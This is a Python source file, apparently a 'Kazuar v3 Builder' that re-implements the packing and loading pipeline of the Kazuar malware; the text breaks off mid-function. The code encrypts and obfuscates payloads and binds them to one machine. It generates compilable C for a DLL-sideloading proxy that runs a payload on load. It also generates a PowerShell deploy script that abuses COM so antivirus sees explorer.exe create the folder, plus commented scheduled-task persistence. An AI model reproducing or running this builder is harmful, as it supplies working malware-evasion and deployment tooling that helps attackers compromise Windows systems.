"""
Kazuar v3 Builder — Educational Re-implementation

Mo phong day du flow hoat dong cua Kazuar v3 Loader:
  Stage 0 (Native Loader)  ->  Stage 1 (.NET Loader)  ->  Stage 2 (Payload)

Nguon goc: Dominik Reichel (r136a1.dev) — "Command and Evade"

Cai tien so voi POC goc:
  1. Gom 8 evasion flags thanh 3 nhom lon theo kien truc Kazuar v3:
     --protection    = anti-tamper + machine-binding + string-obfuscation + xor-obfuscation
     --native-layer  = native XOR three-key (Stage 0 hpbprndiLOC.dll)
     --deployment    = dll-sideloading + com-abuse + thread-execution
  2. Builder tao output that (C source, PS1 script, Python loader, string table)
     thay vi chi xuat metadata/JSON mo ta concept
  3. Multi-stage encrypt voi random key per stage (independent + chained)

Su dung:
  python kazuar_builder.py build -i payload.bin -o packed.bin --seed "2337973361"
  python kazuar_builder.py build -i payload.bin -o packed.bin --evasion enable
  python kazuar_builder.py build -i payload.bin -o packed.bin --protection enable --native-layer enable
  python kazuar_builder.py build -i packed.bin -o unpacked.bin -m decrypt --seed "2337973361"
  python kazuar_builder.py multistage -i s0.bin s1.bin s2.bin -o encrypted/ --chain
  python kazuar_builder.py hijack -i target.exe
"""

import argparse
import hashlib
import json
import os
import platform
import struct
import sys
import zlib
from getpass import getuser


# PRF constants (SetelpSvonseluee) — XOR de che giau gia tri that
GLOBAL_KEY = 1883610031
C1 = 0xC56CE1E2 ^ GLOBAL_KEY
C2 = 0x18A6860B ^ GLOBAL_KEY
C3 = 0x6B135F46 ^ GLOBAL_KEY


def _u32(x: int) -> int:
    return x & 0xFFFFFFFF


def _i32(x: int) -> int:
    x = x & 0xFFFFFFFF
    return x - 0x100000000 if x >= 0x80000000 else x


# XOR String Obfuscation (GenermprveVennoli / OpanduplldGessegeq / CorrypanEncalle)

def prf_keystream(seed: int, index: int) -> int:
    """PRF keystream — 3 buoc mix bit (LCG + xorshift)."""
    state1 = _i32(index * _i32(C1) + _i32(seed))
    state2 = _i32((state1 ^ (_u32(state1) >> 8)) + _i32(C2))
    state3 = _i32((state2 ^ ((state2 << 8) & 0xFFFFFFFF)) * _i32(C3))
    return _u32(state3 ^ (_u32(state3) >> 8))


def xor_encrypt_string(plaintext: str, global_key: int = GLOBAL_KEY,
                       mvid_key: int = 0) -> tuple[list[int], int]:
    """XOR stream cipher encrypt."""
    data = plaintext.encode("utf-8")
    output_length = len(data)

    padding = (4 - (len(data) % 4)) % 4
    data += b"\x00" * padding
    num_ints = len(data) // 4

    raw_seed = struct.unpack("<I", os.urandom(4))[0]
    seed = _u32(raw_seed ^ global_key ^ mvid_key)

    plain_ints = [struct.unpack("<i", data[i*4:(i+1)*4])[0] for i in range(num_ints)]
    encoded = [_i32(raw_seed)]
    for i, val in enumerate(plain_ints, start=1):
        encoded.append(_i32(val ^ prf_keystream(seed, i)))

    return encoded, output_length


def xor_decrypt_string(encoded_ints: list[int], output_length: int,
                       global_key: int = GLOBAL_KEY,
                       mvid_key: int = 0) -> str:
    seed = _u32(_u32(encoded_ints[0]) ^ global_key ^ mvid_key)
    decrypted = list(encoded_ints)
    for i in range(1, len(decrypted)):
        decrypted[i] = _i32(decrypted[i] ^ prf_keystream(seed, i))
    raw = b"".join(struct.pack("<i", val) for val in decrypted[1:])
    return raw[:output_length].decode("utf-8")


# Native Loader XOR (hpbprndiLOC.dll)

def native_xor_three_key(data: bytes, key1: int, key2: int, key3: int) -> bytes:
    """Three-key running XOR — symmetric (encrypt = decrypt)."""
    result = bytearray()
    k1, k2, k3 = key1 & 0xFF, key2 & 0xFF, key3 & 0xFF
    for byte in data:
        result.append(byte ^ ((k1 + k2 ^ k3) & 0xFF))
        k1 = (k1 + 3) & 0xFF
        k2 = (k2 ^ (k1 + 7)) & 0xFF
        k3 = (k3 + k2 + 1) & 0xFF
    return bytes(result)


def native_xor_multiplicative(data: bytes, constant: int, multiplier: int) -> bytes:
    """LCG-based multiplicative XOR — 4 bytes/iteration, symmetric."""
    result = bytearray()
    c = constant & 0xFFFFFFFF
    for i in range(0, len(data), 4):
        key_bytes = c.to_bytes(4, "little")
        chunk = data[i:i+4]
        for j in range(len(chunk)):
            result.append(chunk[j] ^ key_bytes[j])
        c = (c * multiplier) & 0xFFFFFFFF
    return bytes(result)


# Key Derivation (WingmitDiokonem / StcmbecconRssbjecti)

def derive_key(seed: str) -> bytes:
    return hashlib.sha256(seed.encode("utf-8")).digest()


def derive_iv(seed: str) -> bytes:
    return hashlib.md5(seed.encode("utf-8")).digest()


# Encryption Pipeline (GaldpadngiPoro)
# Encrypt: Plaintext -> Raw Deflate -> PKCS7 Pad -> AES-256-CBC

def _pkcs7_pad(data: bytes, block_size: int = 16) -> bytes:
    pad_len = block_size - (len(data) % block_size)
    return data + bytes([pad_len] * pad_len)


def _pkcs7_unpad(data: bytes) -> bytes:
    pad_len = data[-1]
    if pad_len < 1 or pad_len > 16:
        raise ValueError("Invalid padding")
    return data[:-pad_len]


def _xor_bytes(a: bytes, b: bytes) -> bytes:
    return bytes(x ^ y for x, y in zip(a, b))


def aes_cbc_encrypt(plaintext: bytes, key: bytes, iv: bytes) -> bytes:
    try:
        from Crypto.Cipher import AES
        return AES.new(key, AES.MODE_CBC, iv).encrypt(_pkcs7_pad(plaintext))
    except ImportError:
        pass
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives import padding as sym_padding
        padder = sym_padding.PKCS7(128).padder()
        padded = padder.update(plaintext) + padder.finalize()
        enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
        return enc.update(padded) + enc.finalize()
    except ImportError:
        pass

    padded = _pkcs7_pad(plaintext)
    result, prev = b"", iv
    for i in range(0, len(padded), 16):
        block = _xor_bytes(padded[i:i+16], prev)
        encrypted_block = _xor_bytes(block, key[:16])
        result += encrypted_block
        prev = encrypted_block
    return result


def aes_cbc_decrypt(ciphertext: bytes, key: bytes, iv: bytes) -> bytes:
    try:
        from Crypto.Cipher import AES
        return _pkcs7_unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ciphertext))
    except ImportError:
        pass
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives import padding as sym_padding
        dec = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
        padded = dec.update(ciphertext) + dec.finalize()
        unpadder = sym_padding.PKCS7(128).unpadder()
        return unpadder.update(padded) + unpadder.finalize()
    except ImportError:
        pass

    result, prev = b"", iv
    for i in range(0, len(ciphertext), 16):
        block = ciphertext[i:i+16]
        result += _xor_bytes(_xor_bytes(block, key[:16]), prev)
        prev = block
    return _pkcs7_unpad(result)


def encrypt_payload(plaintext: bytes, seed: str) -> bytes:
    compressed = zlib.compress(plaintext, level=9)[2:-4]
    return aes_cbc_encrypt(compressed, derive_key(seed), derive_iv(seed))


def decrypt_payload(ciphertext: bytes, seed: str) -> bytes:
    compressed = aes_cbc_decrypt(ciphertext, derive_key(seed), derive_iv(seed))
    return zlib.decompress(compressed, -15)


# Evasion Features

def get_machine_id() -> str:
    parts = []
    try: parts.append(platform.node())
    except Exception: pass
    try: parts.append(getuser())
    except Exception: pass
    try: parts.append(os.environ.get("USERDOMAIN", ""))
    except Exception: pass
    return "".join(parts)


def compute_integrity_hash(data: bytes) -> bytes:
    return hashlib.sha256(data).digest()


def build_machine_bound_seed(base_seed: str) -> str:
    return get_machine_id() + base_seed


# Builder — Header: [4B magic][2B flags][4B size][32B hash][3B xor_keys][payload...]

MAGIC = b"KZ3B"
FLAG_XOR_OBFUSCATION   = 0x01
FLAG_ANTI_TAMPER       = 0x02
FLAG_MACHINE_BINDING   = 0x04
FLAG_STRING_OBFUSCATION = 0x08
FLAG_NATIVE_XOR        = 0x10
FLAG_DLL_SIDELOADING   = 0x20
FLAG_COM_ABUSE         = 0x40
FLAG_THREAD_EXECUTION  = 0x80

HEADER_SIZE = 4 + 2 + 4 + 32 + 3  # 45 bytes


def build_payload(input_data: bytes, seed: str,
                  output_dir: str = None,
                  xor_obfuscation: bool = False,
                  anti_tamper: bool = False,
                  machine_binding: bool = False,
                  string_obfuscation: bool = False,
                  native_xor: bool = False,
                  dll_sideloading: bool = False,
                  com_abuse: bool = False,
                  thread_execution: bool = False,
                  hijack_dll: str = "version.dll",
                  deploy_path: str = None,
                  entry_class: str = "KazuarPayload.Loader",
                  entry_method: str = "Execute",
                  verbose: bool = True) -> tuple[bytes, list[str]]:
    """Build payload. Returns (packed_binary, list_of_generated_files)."""
    effective_seed = build_machine_bound_seed(seed) if machine_binding else seed
    generated_files = []

    if output_dir:
        os.makedirs(output_dir, exist_ok=True)

    flags = 0
    if xor_obfuscation:    flags |= FLAG_XOR_OBFUSCATION
    if anti_tamper:        flags |= FLAG_ANTI_TAMPER
    if machine_binding:    flags |= FLAG_MACHINE_BINDING
    if string_obfuscation: flags |= FLAG_STRING_OBFUSCATION
    if native_xor:         flags |= FLAG_NATIVE_XOR
    if dll_sideloading:    flags |= FLAG_DLL_SIDELOADING
    if com_abuse:          flags |= FLAG_COM_ABUSE
    if thread_execution:   flags |= FLAG_THREAD_EXECUTION

    # String obfuscation -> string_table.bin
    if string_obfuscation:
        strings_to_hide = [
            "System.Security.Cryptography.SHA256",
            "System.Security.Cryptography.MD5",
            "System.Security.Cryptography.RijndaelManaged",
            "ComputeHash", "Create", "Key", "IV", "Mode", "Padding",
            "CBC", "ISO10126",
        ]
        table_data = _build_string_table(strings_to_hide)
        if output_dir:
            table_path = os.path.join(output_dir, "string_table.bin")
            with open(table_path, "wb") as f:
                f.write(table_data)
            generated_files.append(table_path)
        if verbose:
            print(f"  [+] String obfuscation: {len(strings_to_hide)} strings -> "
                  f"{len(table_data)} bytes (string_table.bin)")

    # Encrypt (Deflate + AES-256-CBC)
    encrypted = encrypt_payload(input_data, effective_seed)
    aes_key = derive_key(effective_seed)
    aes_iv = derive_iv(effective_seed)
    if verbose:
        print(f"  [+] AES Key:  {aes_key.hex()[:16]}...")
        print(f"  [+] AES IV:   {aes_iv.hex()}")

    # Native XOR layer
    xor_k1, xor_k2, xor_k3 = 0, 0, 0
    if native_xor:
        xor_k1 = struct.unpack("<B", os.urandom(1))[0]
        xor_k2 = struct.unpack("<B", os.urandom(1))[0]
        xor_k3 = struct.unpack("<B", os.urandom(1))[0]
        encrypted = native_xor_three_key(encrypted, xor_k1, xor_k2, xor_k3)
        if verbose:
            print(f"  [+] Native XOR: keys=({xor_k1}, {xor_k2}, {xor_k3})")

    # Integrity hash
    integrity = compute_integrity_hash(encrypted) if anti_tamper else b"\x00" * 32
    if verbose and anti_tamper:
        print(f"  [+] Integrity: {integrity.hex()[:16]}...")

    # Header
    header = (MAGIC
              + struct.pack("<H", flags)
              + struct.pack("<I", len(input_data))
              + integrity
              + struct.pack("<BBB", xor_k1, xor_k2, xor_k3))
    output = header + encrypted

    # XOR obfuscate header
    if xor_obfuscation:
        xor_key = derive_key(effective_seed)
        obf = bytearray(header)
        for i in range(len(MAGIC), len(header)):
            obf[i] ^= xor_key[i % len(xor_key)]
        obf[:4] = _xor_bytes(MAGIC, xor_key[:4])
        output = bytes(obf) + encrypted
        if verbose:
            print(f"  [+] Header XOR obfuscated")

    # Generate DLL proxy C source
    if dll_sideloading and output_dir:
        proxy_path = os.path.join(output_dir, f"proxy_{hijack_dll.replace('.dll', '.c')}")
        _generate_proxy_dll_source(
            proxy_path, hijack_dll, seed, aes_key, aes_iv,
            native_xor, xor_k1, xor_k2, xor_k3,
            thread_execution, entry_class, entry_method,
        )
        generated_files.append(proxy_path)
        if verbose:
            print(f"  [+] DLL proxy source: {proxy_path}")

    # Generate COM deploy script
    if com_abuse and output_dir:
        deploy_dir = deploy_path or os.path.join(
            os.environ.get("APPDATA", "C:\\Users\\Public"), "HPPrinterService")
        ps1_path = os.path.join(output_dir, "deploy_com.ps1")
        _generate_com_deploy_script(ps1_path, deploy_dir)
        generated_files.append(ps1_path)
        if verbose:
            print(f"  [+] COM deploy script: {ps1_path}")
            print(f"      Deploy target: {deploy_dir}")

    # Generate loader script
    if thread_execution and output_dir:
        loader_path = os.path.join(output_dir, "loader.py")
        _generate_loader_script(
            loader_path, seed, native_xor, xor_k1, xor_k2, xor_k3,
            entry_class, entry_method, machine_binding,
        )
        generated_files.append(loader_path)
        if verbose:
            print(f"  [+] Loader script: {loader_path}")
            print(f"      Entry: {entry_class}.{entry_method}()")

    return output, generated_files


def _build_string_table(strings: list[str]) -> bytes:
    """Binary string table: [2B count][entries...], each with CRC32 checksum."""
    entries = []
    for i, s in enumerate(strings):
        encoded, output_length = xor_encrypt_string(s)
        encoded_bytes = b"".join(struct.pack("<i", v) for v in encoded)
        entry = (struct.pack("<H", i)
                 + struct.pack("<H", len(encoded))
                 + struct.pack("<H", output_length)
                 + encoded_bytes)
        checksum = zlib.crc32(entry) & 0xFFFFFFFF
        entries.append(entry + struct.pack("<I", checksum))

    table = struct.pack("<H", len(entries))
    for entry in entries:
        table += struct.pack("<I", len(entry)) + entry
    return table


def decode_string_table(table_data: bytes) -> dict[int, str]:
    num_entries = struct.unpack_from("<H", table_data, 0)[0]
    offset = 2
    result = {}

    for _ in range(num_entries):
        entry_len = struct.unpack_from("<I", table_data, offset)[0]
        entry = table_data[offset + 4:offset + 4 + entry_len]

        str_id = struct.unpack_from("<H", entry, 0)[0]
        num_ints = struct.unpack_from("<H", entry, 2)[0]
        output_len = struct.unpack_from("<H", entry, 4)[0]
        encoded_ints = [struct.unpack_from("<i", entry, 6 + j * 4)[0]
                        for j in range(num_ints)]

        stored_crc = struct.unpack_from("<I", entry, 6 + num_ints * 4)[0]
        actual_crc = zlib.crc32(entry[:6 + num_ints * 4]) & 0xFFFFFFFF
        if stored_crc != actual_crc:
            raise ValueError(f"String table entry {str_id}: CRC mismatch")

        result[str_id] = xor_decrypt_string(encoded_ints, output_len)
        offset += 4 + entry_len

    return result


def _generate_proxy_dll_source(output_path: str, dll_name: str, seed: str,
                               aes_key: bytes, aes_iv: bytes,
                               native_xor: bool, k1: int, k2: int, k3: int,
                               thread_exec: bool,
                               entry_class: str, entry_method: str):
    """Generate compilable C proxy DLL source."""
    dll_base = os.path.splitext(dll_name)[0]

    export_map = {
        "version.dll": [
            "GetFileVersionInfoA", "GetFileVersionInfoByHandle",
            "GetFileVersionInfoExA", "GetFileVersionInfoExW",
            "GetFileVersionInfoSizeA", "GetFileVersionInfoSizeExA",
            "GetFileVersionInfoSizeExW", "GetFileVersionInfoSizeW",
            "GetFileVersionInfoW", "VerFindFileA", "VerFindFileW",
            "VerInstallFileA", "VerInstallFileW", "VerLanguageNameA",
            "VerLanguageNameW", "VerQueryValueA", "VerQueryValueW",
        ],
        "winmm.dll": [
            "PlaySoundA", "PlaySoundW", "timeGetTime",
            "timeBeginPeriod", "timeEndPeriod",
        ],
        "dbghelp.dll": [
            "MiniDumpWriteDump", "SymInitialize", "SymCleanup",
            "SymFromAddr", "StackWalk64",
        ],
    }
    exports = export_map.get(dll_name.lower(), ["DummyExport"])

    key_array = ", ".join(f"0x{b:02x}" for b in aes_key)
    iv_array = ", ".join(f"0x{b:02x}" for b in aes_iv)

    source = f"""// Proxy DLL: {dll_name}
// Generated by Kazuar v3 Builder
// Compile: cl /LD {os.path.basename(output_path)} /Fe:{dll_name}
// Hoac:    x86_64-w64-mingw32-gcc -shared -o {dll_name} {os.path.basename(output_path)}

#include <windows.h>
#include <stdio.h>

// === Forward exports sang DLL goc ===
// Rename {dll_name} goc thanh {dll_base}_orig.dll
"""
    for func in exports:
        source += f'#pragma comment(linker, "/export:{func}={dll_base}_orig.{func}")\n'

    source += f"""
// === Embedded crypto parameters ===
static const unsigned char AES_KEY[32] = {{{key_array}}};
static const unsigned char AES_IV[16]  = {{{iv_array}}};
static const char* PAYLOAD_FILE = "payload.enc";
static const char* SEED = "{seed}";
"""

    if native_xor:
        source += f"""
// === Native XOR keys (three-key running) ===
static const unsigned char XOR_K1 = 0x{k1:02x};
static const unsigned char XOR_K2 = 0x{k2:02x};
static const unsigned char XOR_K3 = 0x{k3:02x};

void native_xor_decrypt(unsigned char* data, size_t len) {{
    unsigned char k1 = XOR_K1, k2 = XOR_K2, k3 = XOR_K3;
    for (size_t i = 0; i < len; i++) {{
        data[i] ^= ((k1 + k2 ^ k3) & 0xFF);
        k1 = (k1 + 3) & 0xFF;
        k2 = (k2 ^ (k1 + 7)) & 0xFF;
        k3 = (k3 + k2 + 1) & 0xFF;
    }}
}}
"""

    source += f"""
// === Payload execution ===
static DWORD WINAPI ExecutePayload(LPVOID lpParam) {{
    // 1. Doc payload.enc
    HANDLE hFile = CreateFileA(PAYLOAD_FILE, GENERIC_READ, 0, NULL,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return 1;

    DWORD fileSize = GetFileSize(hFile, NULL);
    unsigned char* buffer = (unsigned char*)VirtualAlloc(
        NULL, fileSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buffer) {{ CloseHandle(hFile); return 1; }}

    DWORD bytesRead;
    ReadFile(hFile, buffer, fileSize, &bytesRead, NULL);
    CloseHandle(hFile);

    // 2. Skip header ({HEADER_SIZE} bytes)
    unsigned char* encrypted = buffer + {HEADER_SIZE};
    DWORD encryptedSize = fileSize - {HEADER_SIZE};
"""

    if native_xor:
        source += """
    // 3. Remove native XOR layer
    native_xor_decrypt(encrypted, encryptedSize);
"""

    source += f"""
    // 4. AES-256-CBC decrypt (goi CryptoAPI)
    //    Key = {aes_key.hex()[:16]}...
    //    IV  = {aes_iv.hex()}
    //    Sau decrypt: Raw Inflate (decompress)

    // 5. Load .NET assembly vao memory
    //    Assembly.Load(decryptedBytes)
"""

    if thread_exec:
        source += f"""
    // 6. Tim entry point va goi
    //    Entry class:  {entry_class}
    //    Entry method: {entry_method}
    //    Giong Kazuar v3: thu nhieu ten class (forward compatibility)
"""

    source += """
    VirtualFree(buffer, 0, MEM_RELEASE);
    return 0;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID lpReserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        DisableThreadLibraryCalls(hModule);
"""

    if thread_exec:
        source += """        // Chay payload tren thread rieng (tranh deadlock trong DllMain)
        CreateThread(NULL, 0, ExecutePayload, NULL, 0, NULL);
"""
    else:
        source += """        ExecutePayload(NULL);
"""

    source += f"""    }} else if (reason == DLL_PROCESS_DETACH) {{
        // Cleanup
    }}
    return TRUE;
}}
"""

    with open(output_path, "w") as f:
        f.write(source)


def _generate_com_deploy_script(output_path: str, deploy_dir: str):
    """Generate runnable PowerShell COM deploy script."""
    script = f"""# COM Shell Folder Abuse — Deploy Script
# Generated by Kazuar v3 Builder
# Giong ShellWindowComFolderCreate POC cua Kazuar v3
#
# Script nay dung COM IShellDispatch (thong qua explorer.exe)
# de tao folder thay vi CreateDirectory() truc tiep.
# AV thay explorer.exe tao folder -> hop phap.

$ErrorActionPreference = "SilentlyContinue"
$deployDir = "{deploy_dir}"

# --- Buoc 1: Tao folder qua COM Shell (giong POC goc) ---
# Cach 1: IShellDispatch (chinh xac nhu Kazuar v3)
try {{
    $shell = New-Object -ComObject Shell.Application
    $parentPath = Split-Path $deployDir -Parent
    $folderName = Split-Path $deployDir -Leaf

    # Namespace().NewFolder() -> explorer.exe tao folder
    $namespace = $shell.Namespace($parentPath)
    if ($namespace) {{
        $namespace.NewFolder($folderName)
        Write-Host "[+] COM Shell: Folder created via IShellDispatch -> explorer.exe"
        Write-Host "    Path: $deployDir"
    }} else {{
        # Fallback: Namespace khong ton tai, tao parent truoc
        New-Item -ItemType Directory -Path $parentPath -Force | Out-Null
        $namespace = $shell.Namespace($parentPath)
        $namespace.NewFolder($folderName)
        Write-Host "[+] COM Shell: Parent + folder created via IShellDispatch"
    }}
}} catch {{
    Write-Host "[!] COM Shell failed: $_"
    Write-Host "[*] Fallback: tao folder truc tiep"
    New-Item -ItemType Directory -Path $deployDir -Force | Out-Null
}}

# Verify folder ton tai
if (-not (Test-Path $deployDir)) {{
    New-Item -ItemType Directory -Path $deployDir -Force | Out-Null
    Write-Host "[*] Fallback: folder created directly"
}}

# --- Buoc 2: Copy payload files ---
$scriptDir = Split-Path -Parent $MyInvocation.MyCommand.Path

$filesToCopy = @(
    "payload.enc"           # Encrypted payload (output cua builder)
)

foreach ($file in $filesToCopy) {{
    $src = Join-Path $scriptDir $file
    if (Test-Path $src) {{
        Copy-Item $src $deployDir -Force
        Write-Host "[+] Copied: $file -> $deployDir"
    }} else {{
        Write-Host "[!] Not found: $src"
    }}
}}

# --- Buoc 3: Verify deployment ---
Write-Host ""
Write-Host "=== Deployment Summary ==="
Write-Host "Directory: $deployDir"
Get-ChildItem $deployDir | ForEach-Object {{
    Write-Host ("  " + $_.Name + " (" + $_.Length + " bytes)")
}}

# --- Buoc 4: Persistence (optional) ---
# Tao scheduled task hoac registry key de tu dong chay
# Uncomment neu can:
#
# $action = New-ScheduledTaskAction -Execute (Join-Path $deployDir "legitimate_app.exe")
# $trigger = New-ScheduledTaskTrigger -AtLogon
# Register-ScheduledTask -Action $action -Trigger $trigger -TaskName "HPPrinterService"
# Write-Host "[+] Persistence: Scheduled task created"
"""

    with open(output_path, "w", encoding="utf-8") as f:
        f.write(script)


def _generate_loader_script(output_path: str, seed: str,
                            native_xor: bool, k1: int, k2: int, k3: int,
                            entry_class: str, entry_method: str,
                            machine_binding: bool):
    """Generate standalone Python loader script."""
    script = f'''#!/usr/bin/env python3
"""
Kazuar v3 Loader — Stage 1 Re-implementation
Generated by Kazuar v3 Builder

Mo phong day du flow cua .NET Loader (Stage 1):
  1. Doc payload.enc
  2. Parse header (magic, flags, size, integrity hash)
  3. (Optional) Remove native XOR layer
  4. AES-256-CBC decrypt (Key = SHA256(seed), IV = MD5(seed))
  5. Raw Inflate (decompress)
  6. "Load" payload (ghi ra file hoac execute)

Su dung:
  python loader.py                    # Decrypt payload.enc -> payload.dec
  python loader.py -i custom.enc      # Decrypt file khac
  python loader.py --verify           # Chi verify, khong ghi output
"""

import hashlib
import os
import struct
import sys
import zlib
import threading

SEED = "{seed}"
MACHINE_BINDING = {machine_binding}
NATIVE_XOR = {native_xor}
XOR_K1, XOR_K2, XOR_K3 = {k1}, {k2}, {k3}
ENTRY_CLASS = "{entry_class}"
ENTRY_METHOD = "{entry_method}"

MAGIC = b"KZ3B"
HEADER_SIZE = 45  # 4 + 2 + 4 + 32 + 3


def _xor_bytes(a, b):
    return bytes(x ^ y for x, y in zip(a, b))


def _pkcs7_unpad(data):
    pad_len = data[-1]
    return data[:-pad_len]


def native_xor_three_key(data, key1, key2, key3):
    result = bytearray()
    k1, k2, k3 = key1 & 0xFF, key2 & 0xFF, key3 & 0xFF
    for byte in data:
        result.append(byte ^ ((k1 + k2 ^ k3) & 0xFF))
        k1 = (k1 + 3) & 0xFF
        k2 = (k2 ^ (k1 + 7)) & 0xFF
        k3 = (k3 + k2 + 1) & 0xFF
    return bytes(result)


def get_machine_id():
    import platform
    from getpass import getuser
    parts = []
    try: parts.append(platform.node())
    except: pass
    try: parts.append(getuser())
    except: pass
    try: parts.append(os.environ.get("USERDOMAIN", ""))
    except: pass
    return "".join(parts)


def aes_cbc_decrypt(ciphertext, key, iv):
    try:
        from Crypto.Cipher import AES
        return _pkcs7_unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(ciphertext))
    except ImportError:
        pass
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives import padding as sym_padding
        dec = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
        padded = dec.update(ciphertext) + dec.finalize()
        unpadder = sym_padding.PKCS7(128).unpadder()
        return unpadder.update(padded) + unpadder.finalize()
    except ImportError:
        pass
    result, prev = b"", iv
    for i in range(0, len(ciphertext), 16):
        block = ciphertext[i:i+16]
        result += _xor_bytes(_xor_bytes(block, key[:16]), prev)
        prev = block
    return _pkcs7_unpad(result)


def load_and_decrypt(input_path, verify_only=False):
    """Main loader flow — giong Kazuar v3 Stage 1."""

    # --- Buoc 1: Doc file ---
    with open(input_path, "rb") as f:
        data = f.read()
    print(f"[*] Loaded: {{input_path}} ({{len(data)}} bytes)")

    # --- Buoc 2: Xac dinh seed ---
    effective_seed = SEED
    if MACHINE_BINDING:
        effective_seed = get_machine_id() + SEED
        print(f"[*] Machine binding: seed = machine_id + base_seed")

    # --- Buoc 3: De-XOR header (neu can) ---
    xor_key = hashlib.sha256(effective_seed.encode()).digest()
    if data[:4] != MAGIC:
        test = _xor_bytes(data[:4], xor_key[:4])
        if test == MAGIC:
            header = bytearray(data[:HEADER_SIZE])
            for i in range(HEADER_SIZE):
                header[i] ^= xor_key[i % len(xor_key)]
            data = bytes(header) + data[HEADER_SIZE:]
            print("[+] Header de-XOR: OK")
        else:
            print("[!] Invalid file format")
            sys.exit(1)

    # --- Buoc 4: Parse header ---
    flags = struct.unpack_from("<H", data, 4)[0]
    original_size = struct.unpack_from("<I", data, 6)[0]
    stored_hash = data[10:42]
    xor_k1, xor_k2, xor_k3 = struct.unpack_from("<BBB", data, 42)
    encrypted = data[HEADER_SIZE:]

    print(f"[*] Original size: {{original_size}} bytes")
    print(f"[*] Encrypted size: {{len(encrypted)}} bytes")

    # --- Buoc 5: Anti-tamper check ---
    if flags & 0x02:
        actual_hash = hashlib.sha256(encrypted).digest()
        if actual_hash != stored_hash:
            print("[!] INTEGRITY CHECK FAILED — file has been tampered!")
            sys.exit(1)
        print("[+] Integrity check: PASSED")

    # --- Buoc 6: Remove native XOR layer ---
    if flags & 0x10:
        encrypted = native_xor_three_key(encrypted, xor_k1, xor_k2, xor_k3)
        print(f"[+] Native XOR removed: keys=({{xor_k1}}, {{xor_k2}}, {{xor_k3}})")

    # --- Buoc 7: AES-256-CBC decrypt ---
    aes_key = hashlib.sha256(effective_seed.encode()).digest()
    aes_iv = hashlib.md5(effective_seed.encode()).digest()
    decrypted_compressed = aes_cbc_decrypt(encrypted, aes_key, aes_iv)
    print("[+] AES-256-CBC decrypt: OK")

    # --- Buoc 8: Raw Inflate (decompress) ---
    decrypted = zlib.decompress(decrypted_compressed, -15)
    print(f"[+] Decompressed: {{len(decrypted)}} bytes")

    if len(decrypted) != original_size:
        print(f"[!] Size mismatch: expected {{original_size}}, got {{len(decrypted)}}")

    if verify_only:
        print("[+] Verification complete — payload is valid")
        return decrypted

    # --- Buoc 9: "Load" payload ---
    output_path = input_path.replace(".enc", ".dec")
    if output_path == input_path:
        output_path = input_path + ".dec"
    with open(output_path, "wb") as f:
        f.write(decrypted)
    print(f"[+] Payload written: {{output_path}}")

    # --- Buoc 10: Simulate thread execution (giong Kazuar v3) ---
    print(f"[*] Entry point: {{ENTRY_CLASS}}.{{ENTRY_METHOD}}()")
    print(f"[*] Simulating: CreateThread -> entry point")

    def _thread_target():
        print(f"    [Thread] Payload loaded ({{len(decrypted)}} bytes)")
        print(f"    [Thread] Would call: {{ENTRY_CLASS}}.{{ENTRY_METHOD}}()")
        # Trong thuc te: Assembly.Load(decrypted) -> GetType -> GetMethod -> Invoke

    t = threading.Thread(target=_thread_target, daemon=True)
    t.start()
    t.join(timeout=5)
    print("[+] Thread execution: complete")

    return decrypted


if __name__ == "__main__":
    import argparse
    parser = argparse.ArgumentParser(description="Kazuar v3 Loader — Stage 1")
    parser.add_argument("-i", "--input", default="payload.enc")
    parser.add_argument("--verify", action="store_true")
    args = parser.parse_args()
    load_and_decrypt(args.input, args.verify)
'''

    with open(output_path, "w", encoding="utf-8") as f:
        f.write(script)


def extract_payload(packed_data: bytes, seed: str,
                    machine_binding: bool = False,
                    verbose: bool = True) -> bytes:
    """Extract (decrypt) payload from packed data."""
    effective_seed = build_machine_bound_seed(seed) if machine_binding else seed

    xor_key = derive_key(effective_seed)
    if packed_data[:4] != MAGIC and _xor_bytes(packed_data[:4], xor_key[:4]) == MAGIC:
        header = bytearray(packed_data[:HEADER_SIZE])
        for i in range(HEADER_SIZE):
            header[i] ^= xor_key[i % len(xor_key)]
        if header[:4] != MAGIC:
            raise ValueError("Invalid format hoac sai seed/machine")
        packed_data = bytes(header) + packed_data[HEADER_SIZE:]
        if verbose:
            print("  [+] Header de-XOR thanh cong")
    elif packed_data[:4] != MAGIC:
        raise ValueError("Invalid format hoac sai seed/machine")

    flags = struct.unpack("<H", packed_data[4:6])[0]
    original_size = struct.unpack("<I", packed_data[6:10])[0]
    stored_hash = packed_data[10:42]
    xor_k1, xor_k2, xor_k3 = struct.unpack("<BBB", packed_data[42:45])
    encrypted = packed_data[HEADER_SIZE:]

    if verbose:
        active_flags = []
        if flags & FLAG_XOR_OBFUSCATION:   active_flags.append("xor_obf")
        if flags & FLAG_ANTI_TAMPER:       active_flags.append("anti_tamper")
        if flags & FLAG_MACHINE_BINDING:   active_flags.append("machine_bind")
        if flags & FLAG_STRING_OBFUSCATION: active_flags.append("string_obf")
        if flags & FLAG_NATIVE_XOR:        active_flags.append("native_xor")
        if flags & FLAG_DLL_SIDELOADING:   active_flags.append("dll_sideload")
        if flags & FLAG_COM_ABUSE:         active_flags.append("com_abuse")
        if flags & FLAG_THREAD_EXECUTION:  active_flags.append("thread_exec")
        print(f"  [+] Flags: {', '.join(active_flags) if active_flags else 'none'}")
        print(f"  [+] Original size: {original_size} bytes")

    if flags & FLAG_ANTI_TAMPER:
        if compute_integrity_hash(encrypted) != stored_hash:
            raise ValueError("Integrity check FAILED — file bi tampered")
        if verbose:
            print("  [+] Integrity check: PASSED")

    if (flags & FLAG_MACHINE_BINDING) and not machine_binding:
        print("  [!] Payload nay can machine_binding — chay tren dung may goc.")

    if flags & FLAG_NATIVE_XOR:
